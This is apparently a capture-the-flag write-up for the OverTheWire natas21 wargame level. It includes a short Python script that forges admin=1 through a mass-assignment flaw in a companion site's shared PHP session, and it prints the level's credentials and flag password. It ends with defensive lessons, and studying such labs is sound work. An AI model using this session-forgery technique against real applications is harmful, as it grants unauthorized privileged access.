INSTRUCTION:

http://natas21.natas.labs.overthewire.org
username: natas21   password: IFekPyrQXftziDEsUr3x21sYuahypdgJ
There are TWO sites here: the main natas21 and a second "experimenter" site
http://natas21-experimenter.natas.labs.overthewire.org
The experimenter site is a "colour/style chooser" form. Goal: become admin on natas21 -> natas22 password.

SOLUTION:

source of the experimenter site: it takes EVERY field i POST and copies it straight into my session:
  foreach($_REQUEST as $key => $val) { $_SESSION[$key] = $val; }
so i can set ANY session key, including admin. and the important part: both sites run on the same domain and SHARE the same PHP session (same PHPSESSID cookie). natas21 itself checks if($_SESSION['admin']==1) -> prints password. so i set admin=1 on the experimenter, then carry that same session cookie over to the main site.

  import requests
  from requests.auth import HTTPBasicAuth
  s=requests.session(); a=HTTPBasicAuth("natas21","IFekPyrQXftziDEsUr3x21sYuahypdgJ")
  # set admin=1 in the shared session via the experimenter form
  s.post("http://natas21-experimenter.natas.labs.overthewire.org/",auth=a,
         data={"submit":"1","admin":"1"})
  # reuse that session on the real site
  print(s.get("http://natas21.natas.labs.overthewire.org/",auth=a).text)

the natas21 page now treats me as admin and prints:
chG9fbe1Tq2eWVMgjYYD1MsfIvN461kJ

password for natas22:
chG9fbe1Tq2eWVMgjYYD1MsfIvN461kJ

KNOWLEDGE:

two apps that share a session store but trust each other blindly = a privilege bridge. the experimenter site let me write arbitrary session keys (mass-assignment: foreach $_REQUEST -> $_SESSION), and because natas21 reads the SAME session it inherited my forged admin=1. lesson: never blanket-copy request params into the session/model (mass assignment), and don't let a low-trust app share a session namespace with a high-trust one. authorization flags must be set only by server logic, never from raw user input.
